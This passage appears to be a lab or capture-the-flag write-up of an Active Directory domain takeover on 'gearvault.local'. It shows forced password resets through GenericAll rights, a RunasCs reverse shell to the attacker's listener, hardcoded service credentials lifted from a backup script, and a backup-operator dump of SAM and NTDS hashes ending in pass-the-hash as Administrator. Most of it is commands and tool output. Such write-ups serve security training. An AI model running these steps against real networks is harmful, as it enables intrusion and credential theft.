krbtgt
DC01$
SHOP-WEB01$
b.brown
a.carter
d.nguyen
r.patel
m.kelly
c.sanches
svc-backup
svc-useradmin
```

From here ill grab all the users

```python
❯❯❯ nxc smb dc01.gearvault.local -u b.brown -p 'BrowN!!!2026' --shares            
SMB         10.0.0.4        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.4        445    DC01             [+] gearvault.local\b.brown:BrowN!!!2026 
SMB         10.0.0.4        445    DC01             [*] Enumerated shares
SMB         10.0.0.4        445    DC01             Share           Permissions     Type       Remark
SMB         10.0.0.4        445    DC01             -----           -----------     ----       ------
SMB         10.0.0.4        445    DC01             ADMIN$                          DISKTREE   Remote Admin
SMB         10.0.0.4        445    DC01             C$                              DISKTREE   Default share
SMB         10.0.0.4        445    DC01             IPC$            READ            IPC        Remote IPC
SMB         10.0.0.4        445    DC01             NETLOGON        READ            DISKTREE   Logon server share 
SMB         10.0.0.4        445    DC01             SYSVOL          READ            DISKTREE   Logon server share 
```

Just default read access on shares

# Bloodhound enumeration

```python
❯❯❯ nxc ldap dc01.gearvault.local -u b.brown -p 'BrowN!!!2026' --dns-server 10.0.0.4 --bloodhound -c All
LDAP        10.0.0.4        389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:gearvault.local) (signing:None) (channel binding:No TLS cert) 
LDAP        10.0.0.4        389    DC01             [+] gearvault.local\b.brown:BrowN!!!2026 
LDAP        10.0.0.4        389    DC01             Resolved collection methods: acl, adcs, container, dcom, group, localadmin, loggedon, objectprops, psremote, rdp, session, trusts
LDAP        10.0.0.4        389    DC01             Excluded collection methods: 
LDAP        10.0.0.4        389    DC01             Bloodhound data collection completed in 0M 22S
LDAP        10.0.0.4        389    DC01             Collecting ADCS data (CertiHound)...
LDAP        10.0.0.4        389    DC01             Found 0 certificate templates
LDAP        10.0.0.4        389    DC01             Found 0 Enterprise CAs
LDAP        10.0.0.4        389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.0.0.4_2026-12-05_175714_bloodhound.zip
```

Ill use nxc to get bloodhound data

![](Pasted%20image%2020261205180213.png)

`b.brown` has GenericAll on 5 different users, this means all can be compromised!

3 of the 5 users arent interesting, they have no outbound and no interesting groups

```python
❯❯❯ bloodyAD --host dc01.gearvault.local -d gearvault.local -u b.brown -p 'BrowN!!!2026' get membership 'c.sanches'

distinguishedName: CN=Users,CN=Builtin,DC=gearvault,DC=local
objectSid: S-1-5-32-545
sAMAccountName: Users

distinguishedName: CN=Domain Users,CN=Users,DC=gearvault,DC=local
objectSid: S-1-5-21-3200346375-2594283208-3089663343-513
sAMAccountName: Domain Users

distinguishedName: CN=IT-Admins,CN=Users,DC=gearvault,DC=local
objectSid: S-1-5-21-3200346375-2594283208-3089663343-1112
sAMAccountName: IT-Admins

❯❯❯ bloodyAD --host dc01.gearvault.local -d gearvault.local -u b.brown -p 'BrowN!!!2026' get membership 'm.kelly'

distinguishedName: CN=Users,CN=Builtin,DC=gearvault,DC=local
objectSid: S-1-5-32-545
sAMAccountName: Users

distinguishedName: CN=Remote Management Users,CN=Builtin,DC=gearvault,DC=local
objectSid: S-1-5-32-580
sAMAccountName: Remote Management Users

distinguishedName: CN=Domain Users,CN=Users,DC=gearvault,DC=local
objectSid: S-1-5-21-3200346375-2594283208-3089663343-513
sAMAccountName: Domain Users
```

`m.kelly` and `c.sanches` are interesting, they dont have outbound but they are part of some interesting groups

One is in remote management which means i can WINRM and the other is in `IT-ADMINS` which i am not yet sure of what that means

# Compromising `c.sanches` and `m.kelly`

```python
❯❯❯ bloodyAD --host dc01.gearvault.local -d gearvault.local -u b.brown -p 'BrowN!!!2026' set password 'c.sanches' 'Password123!'
[+] Password changed successfully!

❯❯❯ bloodyAD --host dc01.gearvault.local -d gearvault.local -u b.brown -p 'BrowN!!!2026' set password 'm.kelly' 'Password123!'
[+] Password changed successfully!
```

Ill change both of their passwords

> This should never be done in a real engagement without EXPLICIT CLIENT PERMISSION

# Access over WINRM as `m.kelly` 

```python
evil-winrm-py -i dc01.gearvault.local -u m.kelly -p 'Password123!'
          _ _            _                             
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _ 
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to 'dc01.gearvault.local:5985' as 'm.kelly'
evil-winrm-py PS C:\Users\m.kelly\Documents>

...[SNIP]...

evil-winrm-py PS C:\> dir


    Directory: C:\


Mode                 LastWriteTime         Length Name                                                                  
----                 -------------         ------ ----                                                                  
d-----        10/18/2026   9:02 AM                Backups                                                               
d-----         3/12/2025  11:02 AM                inetpub                                                               
d-----        10/18/2026   9:02 AM                IT                                                                    
d-----          4/1/2024   7:02 AM                PerfLogs                                                              
d-r---         10/9/2026   4:13 PM                Program Files                                                         
d-r---          4/1/2024   8:16 AM                Program Files (x86)                                                   
d-r---        10/17/2026   1:13 PM                Users                                                                 
d-----         12/4/2026   6:59 PM                Windows                                                               


evil-winrm-py PS C:\>
```

As mentioned in the lab description there is an `IT` directory however i cant access it

`c.sanches` is an IT admin so maybe he can access this?

# Reverse shell as `c.sanches`

So the plan is to use runascs to get a reverse shell as `c.sanches` from my evilwinrm session as `m.kelly`

https://github.com/antonioCoco/RunasCs

```python
evil-winrm-py PS C:\ProgramData> upload RunasCs.exe .
Uploading /home/kali/hsm/gearvault/RunasCs.exe: 100%|█████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 50.5k/50.5k [00:04<00:00, 12.6kB/s]
[+] File uploaded successfully as: C:\ProgramData\RunasCs.exe
evil-winrm-py PS C:\ProgramData>
```

Ill upload it using my `m.kelly` session

```python
evil-winrm-py PS C:\ProgramData> .\RunasCs.exe c.sanches Password123! "cmd /c whoami"
[*] Warning: The logon for user 'c.sanches' is limited. Use the flag combination --bypass-uac and --logon-type '8' to obtain a more privileged token.

gearvault\c.sanches
evil-winrm-py PS C:\ProgramData>
```

And as seen here i can get RCE as `c.sanches`

```python
❯❯❯ rlwrap nc -lnvp 1339
listening on [any] 1339 ...
```

```python
evil-winrm-py PS C:\ProgramData> .\RunasCs.exe c.sanches Password123! powershell.exe -r 192.168.211.2:1339
[*] Warning: The logon for user 'c.sanches' is limited. Use the flag combination --bypass-uac and --logon-type '8' to obtain a more privileged token.

[+] Running in session 0 with process function CreateProcessWithLogonW()
[+] Using Station\Desktop: Service-0x0-13cb4f$\Default
[+] Async process 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' with pid 3844 created in background.
evil-winrm-py PS C:\ProgramData>
```

Now using the built in shell feature ill get a shell

```python
❯❯❯ rlwrap nc -lnvp 1339
listening on [any] 1339 ...
connect to [192.168.211.2] from (UNKNOWN) [10.0.0.4] 50080
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Windows\system32> whoami
whoami
gearvault\c.sanches
PS C:\Windows\system32> 
```

I now have a shell as this user

```python
PS C:\IT> dir
dir


    Directory: C:\IT


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----        10/18/2026   9:02 AM                Logs                                                                 
d-----         10/9/2026   4:22 PM                Scripts                                                              
d-----        10/17/2026   1:20 PM                Tools                                                                


PS C:\IT> 
```

And now as this user i can access this IT dir

# Compromising `svc-backup`

```python
PS C:\IT\Logs> type backup.log
type backup.log
10/18/2026 09:02:14  backup started
10/18/2026 09:07:51  backup started
10/18/2026 09:11:29  job start (user: Administrator)
10/18/2026 09:11:31  svc-backup enabled
C:\Windows\system32\ntdsutil.exe: activate instance ntds
Active instance set to "ntds".
C:\Windows\system32\ntdsutil.exe: ifm
ifm: create full C:\Backups\SystemState\IFM
Creating snapshot...
Snapshot set {3046fa49-e991-477d-8290-75d9749b34af} generated successfully.
Snapshot {64e71e94-48a9-4cf1-827a-40b3b42c0f68} mounted as C:\$SNAP_202610180911_VOLUMEC$\
Snapshot {64e71e94-48a9-4cf1-827a-40b3b42c0f68} is already mounted.
Initiating DEFRAGMENTATION mode...
     Source Database: C:\$SNAP_202610180911_VOLUMEC$\Windows\NTDS\ntds.dit
     Target Database: C:\Backups\SystemState\IFM\Active Directory\ntds.dit

                  Defragmentation  Status (omplete)

          0    10   20   30   40   50   60   70   80   90  100
          |----|----|----|----|----|----|----|----|----|----|
          ...................................................

Copying registry files...
Copying C:\Backups\SystemState\IFM\registry\SYSTEM
Copying C:\Backups\SystemState\IFM\registry\SECURITY
Snapshot {64e71e94-48a9-4cf1-827a-40b3b42c0f68} unmounted.
IFM media created successfully in C:\Backups\SystemState\IFM
ifm: quit
C:\Windows\system32\ntdsutil.exe: quit
System error 86 has occurred.
System.Management.Automation.RemoteException
The specified network password is not correct.
System.Management.Automation.RemoteException

2026/10/18 09:12:22 ERROR 67 (0x00000043) Getting File System Type of Destination \\SHOP-WEB01\Backup$\
The network name cannot be found.


2026/10/18 09:12:22 ERROR 67 (0x00000043) Creating Destination Directory \\SHOP-WEB01\Backup$\
The network name cannot be found.

10/18/2026 09:12:22  done, svc-backup disabled
PS C:\IT\Logs>
```

There is an interesting file in the IT logs

So it looks like this is a scheduled task which is running nightly as shown in the lab desciption. Its enabling the `svc-backup` account (which is currently disabled) then running a backup of NTDS and saving it in `C:\Backups` which `c.sanches` and `m.kelly` dont have access to, i would guess only the `svc-backup` user has access 

What does this tell me:

1. It runs as Administrator on a domain controller and temporarily enables a service account, `svc-backup`.
2. It uses `ntdsutil` in IFM mode (Install From Media) to take a VSS snapshot of the C: drive. From that snapshot it copies:
    
    - `ntds.dit`, the Active Directory database, which holds every domain account's password hash.
    - The `SYSTEM` registry hive, which contains the boot key needed to decrypt `ntds.dit`.
    - The `SECURITY` hive.
    
    All of it is staged in `C:\Backups\SystemState\IFM`.
    
3. It then tries to authenticate to `\\SHOP-WEB01\Backup$` as `svc-backup` and robocopy the staged folder there. Authentication fails (error 86, wrong password) and the share can't be found (error 67).
4. It disables `svc-backup`, then logs "done" without checking whether the copy worked.

```python
PS C:\IT\Scripts> type Backup-SystemState.ps1
type Backup-SystemState.ps1
$ErrorActionPreference = "Continue"
$BackupAccount = "svc-backup"
$Share         = "\\SHOP-WEB01\Backup$"
$ShareUser     = "GEARVAULT\svc-backup"
$SharePass     = "Backup#Svc2026"
$Local         = "C:\Backups\SystemState"
$Ifm           = "C:\Backups\SystemState\IFM"
$Log           = "C:\IT\Logs\backup.log"

New-Item -ItemType Directory -Force -Path $Local, (Split-Path $Log) | Out-Null
"$([DateTime]::Now)  job start (user: $env:USERNAME)" | Add-Content $Log

try {
    Import-Module ActiveDirectory -ErrorAction Stop
    Enable-ADAccount -Identity $BackupAccount -ErrorAction Stop
    Start-Sleep -Seconds 2
    "$([DateTime]::Now)  $BackupAccount enabled" | Add-Content $Log

    if (Test-Path $Ifm) { Remove-Item $Ifm -Recurse -Force }
    ntdsutil "activate instance ntds" "ifm" "create full $Ifm" "quit" "quit" 2>&1 | Add-Content $Log

    net use $Share /user:$ShareUser $SharePass 2>&1 | Add-Content $Log
    robocopy $Ifm $Share /mir /njh /njs /ndl /nc /ns 2>&1 | Add-Content $Log
    net use $Share /delete /y 2>&1 | Out-Null
}
catch {
    "$([DateTime]::Now)  ERROR: $($_.Exception.Message)" | Add-Content $Log
}
finally {
    Disable-ADAccount -Identity $BackupAccount -ErrorAction SilentlyContinue
    "$([DateTime]::Now)  done, $BackupAccount disabled" | Add-Content $Log
}
PS C:\IT\Scripts> 
```

There is hardcoded credentials in the script the `svc-backup` account

```python
❯❯❯ nxc smb dc01.gearvault.local -u svc-backup -p 'Backup#Svc2026'
SMB         10.0.0.4        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.4        445    DC01             [-] gearvault.local\svc-backup:Backup#Svc2026 STATUS_ACCOUNT_DISABLED 
```

These creds are valid, but as found already the account is disabled

There is other scripts in this scripts dir but they arent too interesting

```python
PS C:\IT\Tools> dir
dir


    Directory: C:\IT\Tools


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         10/7/2026   7:02 PM          32256 ntrights.exe                                                         
-a----        10/17/2026   1:20 PM           5120 Unlock-Account.exe                                                   


PS C:\IT\Tools>
```

Inside tools there is two interesting `.exe` files

```python
PS C:\IT\Tools> .\Unlock-Account.exe
.\Unlock-Account.exe
Usage: Unlock-Account.exe <sAMAccountName>
PS C:\IT\Tools>
```

Simply running this tool i can enabled the account, thats handy!

```python
PS C:\IT\Tools> .\Unlock-Account.exe svc-backup
.\Unlock-Account.exe svc-backup
enabled + unlocked: svc-backup
PS C:\IT\Tools>
```

Ill use this on the backup account

```python
❯❯❯ nxc smb dc01.gearvault.local -u svc-backup -p 'Backup#Svc2026'
SMB         10.0.0.4        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.4        445    DC01             [+] gearvault.local\svc-backup:Backup#Svc2026
```

Now this account is enabled, and now compromised!

# Domain Admin!

```python
❯❯❯ nxc smb dc01.gearvault.local -u svc-backup -p 'Backup#Svc2026' -M backup_operator
SMB         10.0.0.4        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.4        445    DC01             [+] gearvault.local\svc-backup:Backup#Svc2026 
BACKUP_O... 10.0.0.4        445    DC01             [*] Triggering RemoteRegistry to start through named pipe...
BACKUP_O... 10.0.0.4        445    DC01             Saved HKLM\SAM to \\10.0.0.4\SYSVOL\SAM_jBXvoKZH
BACKUP_O... 10.0.0.4        445    DC01             Saved HKLM\SECURITY to \\10.0.0.4\SYSVOL\SECURITY_jBXvoKZH
BACKUP_O... 10.0.0.4        445    DC01             [*] Attempting to retrieve boot key live from the remote registry...
BACKUP_O... 10.0.0.4        445    DC01             Boot key retrieved live -- skipping SYSTEM hive save/download.
SMB         10.0.0.4        445    DC01             [*] Copying 'SAM_jBXvoKZH' to '/home/kali/.nxc/logs/DC01_10.0.0.4_2026-12-06_180958.SAM'
SMB         10.0.0.4        445    DC01             [+] File 'SAM_jBXvoKZH' was downloaded to '/home/kali/.nxc/logs/DC01_10.0.0.4_2026-12-06_180958.SAM'
SMB         10.0.0.4        445    DC01             [*] Copying 'SECURITY_jBXvoKZH' to '/home/kali/.nxc/logs/DC01_10.0.0.4_2026-12-06_180958.SECURITY'
SMB         10.0.0.4        445    DC01             [+] File 'SECURITY_jBXvoKZH' was downloaded to '/home/kali/.nxc/logs/DC01_10.0.0.4_2026-12-06_180958.SECURITY'
BACKUP_O... 10.0.0.4        445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:7b55bd1a56f12659bdc0ceb943532b85:::
BACKUP_O... 10.0.0.4        445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BACKUP_O... 10.0.0.4        445    DC01             DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BACKUP_O... 10.0.0.4        445    DC01             GEARVAULT\DC01$:aes256-cts-hmac-sha1-96:dcc19b453e3ec1d0bb3a4088d92141b597c9aec6fdff8fd13cc1c5369f91a214
BACKUP_O... 10.0.0.4        445    DC01             GEARVAULT\DC01$:aes128-cts-hmac-sha1-96:2a9e34966999d39537a8fb7e18eb132b
BACKUP_O... 10.0.0.4        445    DC01             GEARVAULT\DC01$:des-cbc-md5:29ae43d5ecba2a57
BACKUP_O... 10.0.0.4        445    DC01             GEARVAULT\DC01$:plain_password_hex:5ed59fe6e6e78ea5c12a6f40c5751fed226874c9afb29fa0369b10dada61b6db13bd1d2402269e518b0d53c59b56c2e352234f4b3ac2ff14d6cca5f9e13ed3f39ac0d6d7c8186f80e6637b06e9a7246b10498ccb3d152f03ba4954529a059d8bb7a77bd2a1bc911ff8de1165b8c55bda34d368323127dbc75774f1e3482fbbd0d70dfd4fb7624227b56cda574d35f7cfc6ecdbf36dcdd341b76bb839e95dbedef62b9aeedc1a684de146007cc6b9a8c035206b9016308db72d14593221c1284c4c6aad9c32fb69cd4fe47eb4841e09980756585b6327012154d6ee6b7fb494042b903f6d9b564837bd8f5ece793c9bca
BACKUP_O... 10.0.0.4        445    DC01             GEARVAULT\DC01$:aad3b435b51404eeaad3b435b51404ee:ef04826dbc4e08a226f8f7e9f7f13fde:::
BACKUP_O... 10.0.0.4        445    DC01             dpapi_machinekey:0xf6c6e0d4b509ff70e201bea57d56d742247d561d
dpapi_userkey:0xa9f543560aa072014352b55f7bed663071150c1b
BACKUP_O... 10.0.0.4        445    DC01             NL$KM:d6f91ebe2095216a88221f5c92ce2c8abbcf2c385953a43aefa003daeaa5a8cf0e6f9192023e5b4540e2c7a8d5da8b116d776b5f3f7848120fbfa8ce06c2c67c
SMB         10.0.0.4        445    DC01             [+] gearvault.local\DC01$:ef04826dbc4e08a226f8f7e9f7f13fde 
BACKUP_O... 10.0.0.4        445    DC01             [*] Dumping NTDS using DC01$...
SMB         10.0.0.4        445    DC01             [-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
SMB         10.0.0.4        445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.0.0.4        445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:dd8b98b5c8b8465dcee4360c9581aca9:::
SMB         10.0.0.4        445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         10.0.0.4        445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:433effd5a1575cb2d7e767a104109ed7:::
SMB         10.0.0.4        445    DC01             gearvault.local\b.brown:1105:aad3b435b51404eeaad3b435b51404ee:a0f915f9106df4fe1e26eb03be53b5c9:::
SMB         10.0.0.4        445    DC01             gearvault.local\a.carter:1108:aad3b435b51404eeaad3b435b51404ee:2b5e0a5a41b0c80bcfe599227684fb76:::
SMB         10.0.0.4        445    DC01             gearvault.local\d.nguyen:1109:aad3b435b51404eeaad3b435b51404ee:ef285d2c27bd51a0af434040f2abd8e7:::
SMB         10.0.0.4        445    DC01             gearvault.local\r.patel:1110:aad3b435b51404eeaad3b435b51404ee:0771e554bc8445fc6382bb0a20d8409d:::
SMB         10.0.0.4        445    DC01             gearvault.local\m.kelly:1111:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
SMB         10.0.0.4        445    DC01             gearvault.local\c.sanches:1114:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
SMB         10.0.0.4        445    DC01             gearvault.local\svc-backup:1115:aad3b435b51404eeaad3b435b51404ee:b2757250ca5c51ba147f8290277ef407:::
SMB         10.0.0.4        445    DC01             gearvault.local\svc-useradmin:1116:aad3b435b51404eeaad3b435b51404ee:09779e6dd11fa3feda1eb41783488e8b:::
SMB         10.0.0.4        445    DC01             DC01$:1000:aad3b435b51404eeaad3b435b51404ee:ef04826dbc4e08a226f8f7e9f7f13fde:::
SMB         10.0.0.4        445    DC01             SHOP-WEB01$:1103:aad3b435b51404eeaad3b435b51404ee:1b31eb277666940716d126e48e31aa67:::
SMB         10.0.0.4        445    DC01             [+] Dumped 13 NTDS hashes to /home/kali/.nxc/logs/ntds/DC01_10.0.0.4_2026-12-06_180958.ntds of which 11 were added to the database
SMB         10.0.0.4        445    DC01             [*] To extract only enabled accounts from the output file, run the following command: 
SMB         10.0.0.4        445    DC01             [*] grep -iv disabled /home/kali/.nxc/logs/ntds/DC01_10.0.0.4_2026-12-06_180958.ntds | cut -d ':' -f1
BACKUP_O... 10.0.0.4        445    DC01             [*] Using Administrator to clean up files...
SMB         10.0.0.4        445    DC01             [+] gearvault.local\Administrator:dd8b98b5c8b8465dcee4360c9581aca9 (Pwn3d!)
BACKUP_O... 10.0.0.4        445    DC01             [*] Cleaning dump with user Administrator on domain gearvault.local
BACKUP_O... 10.0.0.4        445    DC01             [*] Successfully deleted dump files !
```

Now using the creds i can simply exploit backup perms using the nxc module

```python
❯❯❯ nxc smb dc01.gearvault.local -u Administrator -H 'dd8b98b5c8b8465dcee4360c9581aca9'
SMB         10.0.0.4        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.4        445    DC01             [+] gearvault.local\Administrator:dd8b98b5c8b8465dcee4360c9581aca9 (Pwn3d!)
```

Administrator now compromised!

![](Pasted%20image%2020261206181359.png)

Domain Admin!

